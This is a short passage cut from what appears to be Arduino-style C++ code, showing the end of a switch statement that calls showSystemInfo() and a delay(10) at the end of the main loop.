      case SYSTEM_INFO: showSystemInfo(); break;
    }
  }
  
  delay(10);
}
